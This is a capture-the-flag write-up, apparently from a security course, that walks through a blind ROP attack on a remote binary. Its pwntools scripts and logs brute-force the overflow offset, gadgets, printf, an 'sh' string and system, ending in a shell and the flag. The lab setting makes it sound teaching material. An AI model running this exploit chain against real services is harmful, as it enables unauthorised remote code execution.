![image](https://github.com/Curtico/cse4850-writeups/assets/31411535/2809df8a-3f01-4050-8780-404f98a201f9)

## Brute-forcing an invisible address space

Clearly, we're given a way to connect to the challenge, but we're not given a copy of the binary.  Let's connect and see what we have to work with.

![image](https://github.com/Curtico/cse4850-writeups/assets/31411535/b19fecef-72e7-4931-a771-1943dd63557d)

Looks like we have all the right primitives for a standard `ret2system` attack.  Since we have an option to "check the date", we can assume `system("/bin/date");` is being called.  Option 4 prints a string ending with `sh`.  Option 5 lets us send input.  Option 2 is an obvious stop gadget, and the fact that we're seeing text in the terminal means that either `puts` or `printf` is present in the binary.

Step one is to find the offset at which the stack pointer gets smashed.  To script this, send incrementally large payloads until one of them causes the program to crash.

```py
def find_offset():
    log.info(f"Searching for overflow with range [{OFFSET_MIN}, {OFFSET_MAX})")
    for i in range(OFFSET_MIN, OFFSET_MAX):
        log.info(f"Trying offset: {i}")

        with context.quiet:
            p = start()
            p.recvuntil(b'>>>')
            p.sendline(b'5')
            p.recvuntil(b'>>>')
            p.sendline(cyclic(i))

            if p.recvuntil(b'<<<', timeout=2) == b'':
                p.close()
                return i

            p.close()

    return -1
```

I'm checking for a timeout here, but depending on what sort of mood `pwnlib.tubes` decides to have, it might be better to try-catch an `EOFError`.

```
[*] Searching for overflow with range [1, 100)
[*] Trying offset: 1
[*] Trying offset: 2
[*] Trying offset: 3
[*] Trying offset: 4
[*] Trying offset: 5
[*] Trying offset: 6
[*] Trying offset: 7
[*] Trying offset: 8
[*] Trying offset: 9
[*] Trying offset: 10
[*] Trying offset: 11
[*] Trying offset: 12
[*] Trying offset: 13
[*] Trying offset: 14
[*] Trying offset: 15
[*] Trying offset: 16
[*] Trying offset: 17
[*] Trying offset: 18
[*] Trying offset: 19
[*] Trying offset: 20
[*] Trying offset: 21
[*] Trying offset: 22
[*] Trying offset: 23
[*] Trying offset: 24
[*] Trying offset: 25
[*] Trying offset: 26
[*] Trying offset: 27
[*] Trying offset: 28
[*] Trying offset: 29
[*] Trying offset: 30
[*] Trying offset: 31
[*] Trying offset: 32
[*] Trying offset: 33
[*] Trying offset: 34
[*] Trying offset: 35
[*] Trying offset: 36
[*] Trying offset: 37
[*] Trying offset: 38
[*] Trying offset: 39
[*] Trying offset: 40
[+] Offset found: 40
```

Next step is to find the stop gadget.  This is essentially any return address that does *not* cause a crash.  If the program is still running after receiving your payload, you found a stop gadget.

```py
def find_stop_gadget():
    log.info(f"Searching for stop gadget with range [{hex(STOP_GADGET_MIN)}, {hex(STOP_GADGET_MAX)})")
    for i in range(STOP_GADGET_MIN, STOP_GADGET_MAX):
        log.info(f"Trying instruction at {hex(i)}")

        with context.quiet:
            p = start()
            p.recvuntil(b'>>>')
            p.sendline(b'5')
            p.recvuntil(b'>>>')

            chain = cyclic(offset)
            chain += p64(i)

            p.sendline(chain)

            try:
                p.recvline(timeout=2)
                p.close()
                return i
            except EOFError:
                p.close()

    return -1
```

```
[*] Searching for stop gadget with range [0x400840, 0x400940)
[*] Trying instruction at 0x400840
[*] Trying instruction at 0x400841
[*] Trying instruction at 0x400842
[*] Trying instruction at 0x400843
[*] Trying instruction at 0x400844
[*] Trying instruction at 0x400845
[*] Trying instruction at 0x400846
[*] Trying instruction at 0x400847
[*] Trying instruction at 0x400848
[*] Trying instruction at 0x400849
[*] Trying instruction at 0x40084a
[+] Stop gadget found: 0x40084a
```

Now that we have a stop gadget, we can start looking for the six pops at the end of `__libc_csu_init` (a.k.a. BROP gadget).  This time, our payload needs to have six 8-byte chunks of garbage data after our guessed BROP gadget address, followed by the stop gadget.  If we make it to the stop gadget without crashing, we found the BROP gadget.

```py
def find_brop_gadget():
    log.info(f"Searching for BROP gadget with range [{hex(BROP_GADGET_MIN)}, {hex(BROP_GADGET_MAX)})")
    for i in range(BROP_GADGET_MIN, BROP_GADGET_MAX):
        log.info(f"Trying instruction at {hex(i)}")

        with context.quiet:
            p = start()
            p.recvuntil(b'>>>')
            p.sendline(b'5')
            p.recvuntil(b'>>>')

            chain = cyclic(offset)
            chain += p64(i) # brop gadget
            chain += p64(0xdeadbeef) * 6
            chain += p64(stop_gadget)

            p.sendline(chain)

            try:
                p.recvline(timeout=2)
                p.close()
                return i
            except EOFError:
                p.close()

    return -1
```

```
[*] Searching for BROP gadget with range [0x4009e6, 0x400ae6)
[*] Trying instruction at 0x4009e6
[*] Trying instruction at 0x4009e7
[*] Trying instruction at 0x4009e8
[*] Trying instruction at 0x4009e9
[*] Trying instruction at 0x4009ea
[*] Trying instruction at 0x4009eb
[*] Trying instruction at 0x4009ec
[*] Trying instruction at 0x4009ed
[*] Trying instruction at 0x4009ee
[*] Trying instruction at 0x4009ef
[*] Trying instruction at 0x4009f0
[*] Trying instruction at 0x4009f1
[*] Trying instruction at 0x4009f2
[*] Trying instruction at 0x4009f3
[*] Trying instruction at 0x4009f4
[*] Trying instruction at 0x4009f5
[*] Trying instruction at 0x4009f6
[*] Trying instruction at 0x4009f7
[*] Trying instruction at 0x4009f8
[*] Trying instruction at 0x4009f9
[*] Trying instruction at 0x4009fa
[*] Trying instruction at 0x4009fb
[*] Trying instruction at 0x4009fc
[*] Trying instruction at 0x4009fd
[*] Trying instruction at 0x4009fe
[*] Trying instruction at 0x4009ff
[*] Trying instruction at 0x400a00
[*] Trying instruction at 0x400a01
[*] Trying instruction at 0x400a02
[*] Trying instruction at 0x400a03
[*] Trying instruction at 0x400a04
[*] Trying instruction at 0x400a05
[*] Trying instruction at 0x400a06
[*] Trying instruction at 0x400a07
[*] Trying instruction at 0x400a08
[*] Trying instruction at 0x400a09
[*] Trying instruction at 0x400a0a
[+] BROP gadget found: 0x400a0a
```

Next up is to find the PLT entry for `printf` or `puts`.  We'll use `brop_gadget + 9` for the address of `pop rdi`, and have our theoretical "`printf`" print out the contents of its own address.  If we get anything with `\xff` printed to `stdout`, we've found our print function.

```py
def find_printf():
    log.info(f"Searching for PLT.printf with range [{hex(PLT_MIN)}, {hex(PLT_MAX)})")
    for i in range(PLT_MIN, PLT_MAX):
        log.info(f"Trying instruction at {hex(i)}")

        with context.quiet:
            p = start()
            p.recvuntil(b'>>>')
            p.sendline(b'5')
            p.recvuntil(b'>>>')

            chain = cyclic(offset)
            chain += p64(ret)
            chain += p64(pop_rdi)
            chain += p64(i)
            chain += p64(i)

            p.sendline(chain)

            try:
                response = p.recvline(timeout=2)
                p.close()
                #print(response)
                if b'\xff' in response:
                    return i
            except EOFError:
                p.close()

    return -1
```

```
[*] Searching for PLT.printf with range [0x4006c0, 0x4007c0)
[*] Trying instruction at 0x4006c0
[*] Trying instruction at 0x4006c1
[*] Trying instruction at 0x4006c2
[*] Trying instruction at 0x4006c3
[*] Trying instruction at 0x4006c4
[*] Trying instruction at 0x4006c5
[*] Trying instruction at 0x4006c6
[*] Trying instruction at 0x4006c7
[*] Trying instruction at 0x4006c8
[*] Trying instruction at 0x4006c9
[*] Trying instruction at 0x4006ca
[*] Trying instruction at 0x4006cb
[*] Trying instruction at 0x4006cc
[*] Trying instruction at 0x4006cd
[*] Trying instruction at 0x4006ce
[*] Trying instruction at 0x4006cf
[*] Trying instruction at 0x4006d0
[+] PLT.printf found: 0x4006d0
```

Almost done.  Now that we have `printf`, we need to start leaking strings so we can find the address of that `sh` from earlier.  This one is simple.  If the server responds with `sh` after sending our payload, we found it.

```py
def find_sh():
    log.info(f"Leaking strings in range [{hex(DATA_MIN)}, {hex(DATA_MAX)})")
    i = DATA_MIN
    while i < DATA_MAX:
        with context.quiet:
            p = start()
            p.recvuntil(b'>>>')
            p.sendline(b'5')
            p.recvuntil(b'>>>')

            chain = cyclic(offset)
            chain += p64(ret)
            chain += p64(pop_rdi)
            chain += p64(i)
            chain += p64(printf)

            p.sendline(chain)

            try:
                response = p.recvline(timeout=2)
                p.close()
                print(f"{hex(i)}: {response}")

                if b'sh' in response:
                    return (i - 1) + response.index(b'sh')
                i += len(response)
            except:
                p.close()
                i += 1

    return -1
```

```
[*] Leaking strings in range [0x400a30, 0x400b30)
0x400a30: b' \x01Welcome to the Opera\n'
0x400a47: b' OperaWelcome to the Opera\n'
0x400a62: b' Welcome to the Opera\n'
0x400a78: b' ist of music notesWelcome to the Opera\n'
0x400aa0: b' econdsWelcome to the Opera\n'
0x400abc: b' Quiet the crowdWelcome to the Opera\n'
0x400ae1: b' oice >>> Welcome to the Opera\n'
0x400b00: b'  G# A A# BWelcome to the Opera\n'
0x400b20: b' sssssssssssssshWelcome to the Opera\n'
[+] "sh" found: 0x400b2d
```

Now all that's left is to find the address of `system`.  Using the BROP gadget, load the address of `sh` into `rdi`, then make a guess to try and call `system`.  If the program doesn't crash, try sending `cat flag.txt`.  If there's no flag in the output, keep guessing.

```py
def get_shell():
    log.info(f"Looking for system in range [{hex(TEXT_MIN)}, {hex(TEXT_MAX)})")
    for i in range(TEXT_MIN, TEXT_MAX):
        with context.quiet:
            p = start()
            p.recvuntil(b'>>>')
            p.sendline(b'5')
            p.recvuntil(b'>>>')

            chain = cyclic(offset)
            chain += p64(ret)
            chain += p64(pop_rdi)
            chain += p64(sh)
            chain += p64(i)

            p.sendline(chain)

            try:
                response = p.recvline(timeout=2)
                if response == b'':
                    p.sendline(b'cat flag.txt')
                    response = p.recvline().strip()
                    p.close()
                    return response
            except:
                p.close()

    return -1
```

```
[*] Looking for system in range [0x4006c0, 0x400ae6)
[+] SUCCESS: flag{All_th1s_t1me_wuz_!wast3d}
```

I got really lucky with `system` right on the first address I tried.

**flag{All_th1s_t1me_wuz_!wast3d}**
